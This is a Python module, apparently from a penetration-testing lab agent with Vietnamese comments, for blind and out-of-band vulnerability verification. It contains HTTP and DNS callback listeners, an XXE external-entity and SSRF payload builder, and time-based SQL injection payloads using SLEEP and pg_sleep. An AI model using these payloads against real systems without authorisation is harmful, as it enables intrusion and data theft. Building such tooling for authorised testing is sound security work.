"""Blind / Out-of-Band (OOB) verification for authorized lab targets.

Ba cơ chế kiểm chứng mù, dùng khi response không phản ánh trực tiếp kết quả:

1. **Time-based blind**: gửi payload gây trễ phía server (``SLEEP``/``pg_sleep``)
   rồi so độ trễ với baseline lành. Nếu độ trễ quan sát ≈ độ trễ yêu cầu
   (trừ sai số) thì payload đã thực thi — kể cả khi WAF/app không trả dữ liệu.
2. **OOB callback server**: HTTP server nhỏ chạy trên localhost, nhận hit từ
   server mục tiêu khi payload chứa URL callback (điển hình: SSRF qua
   ``/books/fetch-cover/?url=<callback>``). Mỗi lần kiểm thử dùng token riêng
   để không lẫn hit giữa các case.
3. **DNS OOB**: UDP listener ghi lại query DNS cho ``<token>.<domain>`` —
   dùng khi target chỉ phân giải tên miền (SSRF/XXE trigger lookup) mà không
   fetch HTTP. Xem ghi chú hạ tầng trong DNSCallbackServer: cần domain công
   khai có NS trỏ về listener (hoặc lab resolver forward zone đó về listener);
   trên localhost thuần thì không phân giải được nên chỉ test được bằng cách
   gửi query trực tiếp tới listener.

Chỉ dùng trong lab (bind 127.0.0.1/0.0.0.0 theo cấu hình, token ngẫu nhiên, tự tắt khi xong).
"""

from __future__ import annotations

import logging
import secrets
import socket
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Callable
from urllib.parse import urlparse

logger = logging.getLogger("attack_lab.agent.oob")


def _register_minted_token(
    lock: threading.Lock,
    minted: dict[str, None],
    hits: dict[str, list[dict[str, Any]]],
    token: str,
    max_tokens: int,
) -> None:
    """Tracks a minted OOB token with FIFO eviction aligned across hits storage."""
    with lock:
        minted[token] = None
        while len(minted) > max_tokens:
            evicted = next(iter(minted))
            minted.pop(evicted, None)
            hits.pop(evicted, None)


class OOBCallbackServer:
    """HTTP server nhỏ ghi lại mọi request chạm vào URL callback có token."""

    # Giới hạn bộ nhớ: chỉ giữ 200 token gần nhất và tối đa 20 hit/token.
    MAX_TOKENS = 200
    MAX_HITS_PER_TOKEN = 20
    # Giới hạn đọc body một request: header độc hại không được ép server đọc
    # vô hạn; body lưu trữ vẫn chỉ giữ 500 ký tự đầu (xem _record).
    MAX_BODY_READ = 65536

    def __init__(self, host: str = "127.0.0.1", port: int = 0) -> None:
        self.host = host
        self._requested_port = port
        self._server: ThreadingHTTPServer | None = None
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()
        self._minted_tokens: dict[str, None] = {}
        self._hits: dict[str, list[dict[str, Any]]] = {}

    # -- vòng đời ---------------------------------------------------------
    def start(self) -> str:
        """Khởi động server trên cổng tạm (port=0) và trả về base URL."""
        if self._server is not None:
            return self.base_url
        server = self

        class _Handler(BaseHTTPRequestHandler):
            def _record(self) -> None:
                parsed = urlparse(self.path)
                token = parsed.path.strip("/").split("/")[0] if parsed.path.strip("/") else ""
                try:
                    length = int(self.headers.get("Content-Length") or 0)
                except ValueError:
                    length = 0
                # Giới hạn đọc trước khi lưu: header độc hại không được ép
                # server đọc vô hạn; body lưu trữ vẫn chỉ giữ 500 ký tự đầu.
                length = max(0, min(length, server.MAX_BODY_READ))
                body = self.rfile.read(length) if length > 0 else b""
                hit = {
                    "token": token,
                    "method": self.command,
                    "path": self.path,
                    "time": time.time(),
                    "client": self.client_address[0],
                    "user_agent": self.headers.get("User-Agent"),
                    "body": body[:500].decode("utf-8", errors="replace"),
                }
                with server._lock:
                    if not token or token not in server._minted_tokens:
                        return
                    bucket = server._hits.setdefault(token, [])
                    if len(bucket) < server.MAX_HITS_PER_TOKEN:
                        bucket.append(hit)
                logger.info("OOB callback hit: token=%s method=%s", token, self.command)

            def do_GET(self) -> None:  # noqa: N802
                self._record()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"ok")

            def do_POST(self) -> None:  # noqa: N802
                self._record()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *args: Any) -> None:  # noqa: ANN401
                pass

        self._server = ThreadingHTTPServer((self.host, self._requested_port), _Handler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        logger.info("OOB callback server listening on %s", self.base_url)
        return self.base_url

    def stop(self) -> None:
        """Dừng server (idempotent)."""
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None
            self._thread = None

    # -- token & hit ------------------------------------------------------
    @property
    def base_url(self) -> str:
        port = self._server.server_address[1] if self._server else self._requested_port
        return f"http://{self.host}:{port}"

    @property
    def is_running(self) -> bool:
        return self._server is not None

    def new_token(self, label: str = "") -> str:
        """Sinh token riêng cho một lần kiểm thử (gắn vào URL callback)."""
        # Nhãn chỉ giữ ký tự an toàn cho URL path: "/" trong nhãn sẽ làm
        # _record tách path sai và hit không bao giờ khớp token.
        safe_label = "".join(ch for ch in label if ch.isalnum() or ch in "-_")
        token = f"{safe_label}-{secrets.token_urlsafe(8)}" if safe_label else secrets.token_urlsafe(12)
        _register_minted_token(self._lock, self._minted_tokens, self._hits, token, self.MAX_TOKENS)
        return token

    def callback_url(self, token: str) -> str:
        return f"{self.base_url}/{token}"

    def hits(self, token: str) -> list[dict[str, Any]]:
        with self._lock:
            return list(self._hits.get(token, []))

    def wait_for_hit(self, token: str, timeout: float = 5.0) -> list[dict[str, Any]]:
        """Poll tới khi có hit hoặc hết timeout; trả về danh sách hit (có thể rỗng)."""
        deadline = time.monotonic() + max(0.0, timeout)
        while time.monotonic() < deadline:
            found = self.hits(token)
            if found:
                return found
            time.sleep(0.05)
        return self.hits(token)


def build_dns_oob_payload(family: str, dns_name: str) -> str:
    """Gói tên miền DNS OOB thành payload theo họ tấn công.

    SSRF: URL http://<dns_name>/ — target fetch URL → phân giải DNS.
    XXE: thực thể ngoài trỏ tới http://<dns_name>/ — parser phân giải khi đọc.
    Họ khác: trả về chính tên miền (dùng khi target tự lookup hostname).
    """
    if family.upper() == "XXE":
        return f'<!ENTITY xxe SYSTEM "http://{dns_name}/">'
    if family.upper() == "SSRF":
        return f"http://{dns_name}/"
    return dns_name


class DNSCallbackServer:
    """UDP DNS listener ghi lại query cho ``<token>.<domain>``.

    GIỚI HẠN HẠ TẦNG — đọc trước khi dùng: để DNS OOB hoạt động thật, cần
    một domain công khai mà NS record trỏ về máy chạy listener này (hoặc một
    lab resolver được cấu hình forward zone đó về listener). Target phải phân
    giải được ``<token>.<domain>`` về listener; trên localhost thuần hoặc
    mạng không có NS delegation thì query không bao giờ tới được — code chỉ
    cung cấp listener + builder, hạ tầng do người vận hành chuẩn bị. Port
    mặc định 53 (cần quyền root/admin); test dùng cổng cao (vd 15353).

    Token chỉ dùng ký tự hex (an toàn cho DNS label, tối đa 63 ký tự/label).
    Server trả lời A record 127.0.0.1 để resolver không retry liên tục.
    """

    MAX_TOKENS = 200
    MAX_HITS_PER_TOKEN = 20

    def __init__(self, host: str = "0.0.0.0", port: int = 53, domain: str = "oob.pbl6.lab") -> None:
        self.host = host
        self._requested_port = port
        self.domain = domain.rstrip(".").lower()
        # Một listener UDP phục vụ được nhiều domain cùng lúc (mỗi stream
        # SSE có thể dùng domain khác trên cùng cổng — bind 2 lần cùng
        # cổng sẽ làm query chỉ tới 1 socket). _extract_token() thử mọi
        # domain đã đăng ký; dns_name(token, domain) sinh tên đúng domain.
        self.domains: set[str] = {self.domain}
        self._sock: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._minted_tokens: dict[str, None] = {}
        self._hits: dict[str, list[dict[str, Any]]] = {}

    def add_domain(self, domain: str) -> None:
        """Đăng ký thêm 1 domain cho listener đang chạy (không restart)."""
        with self._lock:
            self.domains.add(domain.rstrip(".").lower())

    # -- vòng đời ---------------------------------------------------------
    def start(self) -> str:
        """Khởi động listener UDP và trả về domain dùng cho probe."""
        if self._sock is not None:
            return self.domain
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self._requested_port))
        sock.settimeout(0.2)
        self._sock = sock
        self._stop.clear()
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()
        logger.info("DNS OOB listener on %s:%d domain=%s", self.host, self.port, self.domain)
        return self.domain

    def stop(self) -> None:
        """Dừng listener (idempotent)."""
        self._stop.set()
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None
        if self._thread is not None:
            self._thread.join(timeout=1.0)
            self._thread = None

    @property
    def port(self) -> int:
        if self._sock is not None:
            return self._sock.getsockname()[1]
        return self._requested_port

    @property
    def is_running(self) -> bool:
        return self._sock is not None

    # -- xử lý query ------------------------------------------------------
    def _serve(self) -> None:
        sock = self._sock
        while sock is not None and not self._stop.is_set():
            try:
                data, addr = sock.recvfrom(2048)
            except socket.timeout:
                continue
            except OSError:
                break
            try:
                self._handle(data, addr, sock)
            except Exception as exc:  # noqa: BLE001 - listener không được chết vì 1 gói lỗi
                logger.debug("DNS OOB: bỏ qua gói lỗi: %s", exc)

    def _handle(self, data: bytes, addr: tuple[str, int], sock: socket.socket) -> None:
        if len(data) < 12:
            return
        txid, _flags, qdcount = struct.unpack(">HHH", data[:6])
        if qdcount < 1:
            return
        qname, offset = self._read_name(data, 12)
        if qname is None or offset + 4 > len(data):
            return
        qtype, _qclass = struct.unpack(">HH", data[offset:offset + 4])
        token = self._extract_token(qname)
        if token is None:
            return
        hit = {
            "token": token,
            "qname": qname,
            "qtype": qtype,
            "time": time.time(),
            "client": addr[0],
        }
        with self._lock:
            if token not in self._minted_tokens:
                return
            bucket = self._hits.setdefault(token, [])
            if len(bucket) < self.MAX_HITS_PER_TOKEN:
                bucket.append(hit)
        logger.info("DNS OOB hit: token=%s qname=%s", token, qname)
        # Chỉ phản hồi DNS khi token hợp lệ thuộc domain đã đăng ký (tránh open UDP responder).
        question = data[12:offset + 4]
        header = struct.pack(">HHHHHH", txid, 0x8180, 1, 1, 0, 0)
        answer = struct.pack(">HHHIH", 0xC00C, 1, 1, 60, 4) + socket.inet_aton("127.0.0.1")
        sock.sendto(header + question + answer, addr)

    @staticmethod
    def _read_name(data: bytes, offset: int) -> tuple[str | None, int]:
        """Đọc qname dạng label (không hỗ trợ compression ở question)."""
        labels: list[str] = []
        pos = offset
        while pos < len(data):
            length = data[pos]
            if length == 0:
                return ".".join(labels), pos + 1
            if length & 0xC0:
                return None, pos
            pos += 1
            if pos + length > len(data):
                return None, pos
            labels.append(data[pos:pos + length].decode("utf-8", errors="replace"))
            pos += length
        return None, pos

    def _extract_token(self, qname: str) -> str | None:
        """Token = phần trước domain (vd abc123.oob.pbl6.lab → abc123).

        Thử mọi domain đã đăng ký (listener dùng chung 1 cổng cho nhiều
        stream khác domain): token khớp domain nào thì lấy phần trước
        domain đó.
        """
        name = qname.rstrip(".").lower()
        with self._lock:
            domains = set(self.domains)
        for dom in domains:
            suffix = "." + dom
            if name.endswith(suffix):
                token = name[: -len(suffix)]
                return token or None
        return None

    # -- token & hit ------------------------------------------------------
    def new_token(self, label: str = "") -> str:
        """Sinh token hex an toàn cho DNS label."""
        safe_label = "".join(ch for ch in label.lower() if ch.isalnum() or ch == "-")
        suffix = secrets.token_hex(6)
        token = f"{safe_label}-{suffix}" if safe_label else suffix
        _register_minted_token(self._lock, self._minted_tokens, self._hits, token, self.MAX_TOKENS)
        return token

    def dns_name(self, token: str, domain: str | None = None) -> str:
        """Tên miền đầy đủ cho token; domain=None dùng domain chính.

        Stream dùng domain khác domain chính của listener (dùng chung cổng)
        phải truyền đúng domain của mình, nếu không target sẽ phân giải
        nhầm domain và query không khớp token.
        """
        return f"{token}.{(domain or self.domain).rstrip('.').lower()}"

    def hits(self, token: str) -> list[dict[str, Any]]:
        with self._lock:
            return list(self._hits.get(token, []))

    def wait_for_hit(self, token: str, timeout: float = 5.0) -> list[dict[str, Any]]:
        """Poll tới khi có hit hoặc hết timeout; trả về danh sách hit (có thể rỗng)."""
        deadline = time.monotonic() + max(0.0, timeout)
        while time.monotonic() < deadline:
            found = self.hits(token)
            if found:
                return found
            time.sleep(0.05)
        return self.hits(token)


def time_based_verdict(
    baseline_ms: float,
    probe_ms: float,
    delay_s: float,
    margin_s: float = 0.5,
) -> bool:
    """Kết luận time-based blind: True khi probe trễ hơn baseline ≈ delay yêu cầu.

    Ngưỡng: ``probe - baseline >= (delay_s - margin_s) * 1000``. Margin trừ hao
    jitter mạng/lab; baseline nên là trung vị của vài lần đo lành.
    """
    threshold_ms = max(0.0, (delay_s - margin_s)) * 1000.0
    return (probe_ms - baseline_ms) >= threshold_ms


# Payload gây trễ theo họ tấn công (chỉ dùng khi target hỗ trợ hàm tương ứng;
# nếu backend không hỗ trợ thì verdict luôn False — không kết luận sai).
DELAY_PAYLOADS: dict[str, list[str]] = {
    "SQL_INJECTION": [
        "' OR SLEEP({delay})-- ",
        "' AND SLEEP({delay})-- ",
        "'; SELECT pg_sleep({delay})-- ",
        "' OR pg_sleep({delay})-- ",
    ],
}


class BlindVerifier:
    """Kiểm chứng time-based blind qua một hàm đo latency có sẵn (sync).

    ``measure_fn(payload)`` nhận payload (``None`` = request lành) và trả về
    latency_ms (float) hoặc object/dict có ``latency_ms``. Runner truyền một
    closure tự đóng gói params/json theo request_type của case.
    """

    def __init__(
        self,
        delay_s: float = 2.0,
        margin_s: float = 0.5,
        baseline_samples: int = 2,
    ) -> None:
        self.delay_s = delay_s
        self.margin_s = margin_s
        self.baseline_samples = max(1, baseline_samples)

    @staticmethod
    def _latency_of(result: Any) -> float:
        if result is None:
            return 0.0
        if isinstance(result, (int, float)):
            return float(result)
        if isinstance(result, dict):
            return float(result.get("latency_ms") or 0.0)
        return float(getattr(result, "latency_ms", 0.0) or 0.0)

    def verify(self, family: str, measure_fn: Callable[[str | None], Any]) -> dict[str, Any]:
        """Chạy kiểm chứng time-based blind cho một họ tấn công.

        Trả về dict có ``confirmed`` + các số đo để báo cáo đối chiếu.
        """
        samples = sorted(self._latency_of(measure_fn(None)) for _ in range(self.baseline_samples))
        mid = len(samples) // 2
        baseline_ms = samples[mid] if len(samples) % 2 == 1 else (samples[mid - 1] + samples[mid]) / 2.0
        delay_payloads = DELAY_PAYLOADS.get(family.upper(), [])
        attempts: list[dict[str, Any]] = []
        confirmed = False
        for template in delay_payloads:
            probe_payload = template.format(delay=int(self.delay_s))
            probe_ms = self._latency_of(measure_fn(probe_payload))
            verdict = time_based_verdict(baseline_ms, probe_ms, self.delay_s, self.margin_s)
            attempts.append(
                {
                    "payload": probe_payload,
                    "probe_ms": round(probe_ms, 2),
                    "confirmed": verdict,
                }
            )
            if verdict:
                confirmed = True
                break
        return {
            "family": family,
            "delay_s": self.delay_s,
            "baseline_ms": round(baseline_ms, 2),
            "threshold_ms": round(max(0.0, (self.delay_s - self.margin_s)) * 1000.0, 2),
            "confirmed": confirmed,
            "attempts": attempts,
        }
